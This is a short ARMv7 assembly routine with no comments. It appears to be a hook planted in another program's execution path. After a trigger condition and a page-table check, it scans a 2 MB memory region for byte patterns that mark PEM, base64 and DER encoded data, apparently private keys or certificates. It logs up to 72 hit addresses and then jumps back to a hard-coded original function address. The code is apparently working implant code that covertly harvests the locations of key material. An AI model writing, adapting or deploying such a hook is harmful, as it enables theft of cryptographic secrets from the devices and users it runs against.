    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_tail
    ldr r0, =__REQ_VA__
    ldr r1, [r0]
    ldr r2, =0x31505753
    cmp r1, r2
    bne refuse
    ldr r2, [r0, #8]
    ldr r3, =0x200000
    cmp r2, r3
    bne refuse
    ldr r1, [r0, #4]
    lsr r3, r1, #20
    lsl r3, r3, #2
    ldr r2, =0x3F004000
    add r2, r2, r3
    ldr r2, [r2]
    lsr r3, r3, #2
    lsl r3, r3, #20
    ldr r1, =0x1D406
    orr r1, r3, r1
    cmp r2, r1
    bne refuse
    ldr r0, =__REQ_VA__
    ldr r1, [r0, #4]
    str r1, [r0, #12]
    ldr r3, [r0, #4]
    ldr r2, [r0, #8]
    add r3, r3, r2
    str r3, [r0, #16]
    mov r3, #0
    str r3, [ip, #0x28]
scan_loop:
    ldr r2, [r0, #16]
    cmp r1, r2
    bhs scan_done
    ldrb r2, [r1]
    cmp r2, #0x2D
    beq cmp_pem
    cmp r2, #0x4D
    beq cmp_b64
    cmp r2, #0x30
    beq cmp_der
    add r1, r1, #1
    b scan_loop
cmp_pem:
    mov r2, #40
    str r2, [r0, #20]
    mov r2, #26
    str r2, [r0, #24]
    mov r2, #1
    str r2, [r0, #32]
    b compare
cmp_der:
    mov r2, #66
    str r2, [r0, #20]
    mov r2, #24
    str r2, [r0, #24]
    mov r2, #1
    str r2, [r0, #32]
    b compare
cmp_b64:
    mov r2, #90
    str r2, [r0, #20]
    mov r2, #32
    str r2, [r0, #24]
    mov r2, #1
    str r2, [r0, #32]
    b compare
compare:
    ldr r2, [r0, #32]
    ldr r3, [r0, #24]
    cmp r2, r3
    bhs emit_hit
    ldr r3, [r0, #20]
    add r3, r3, r2
    add r3, r3, r0
    ldrb r3, [r3]
    add r2, r1, r2
    ldrb r2, [r2]
    cmp r2, r3
    bne fail_adv
    ldr r2, [r0, #32]
    add r2, r2, #1
    str r2, [r0, #32]
    b compare
fail_adv:
    add r1, r1, #1
    b scan_loop
emit_hit:
    ldr r2, [ip, #0x28]
    cmp r2, #72
    bhs emit_nostore
    lsl r3, r2, #2
    add r3, r3, #0x40
    add r3, r3, ip
    str r1, [r3]
emit_nostore:
    ldr r2, [ip, #0x28]
    add r2, r2, #1
    str r2, [ip, #0x28]
    add r1, r1, #1
    b scan_loop
scan_done:
    ldr r1, [r0, #16]
    str r1, [ip, #0x2C]
    ldr r3, =0x52454144
    str r3, [ip, #0x30]
    mov r3, #1
    str r3, [ip, #0x24]
    b exit_tail
refuse:
    mov r3, #0xE0
    str r3, [ip, #0x24]
exit_tail:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
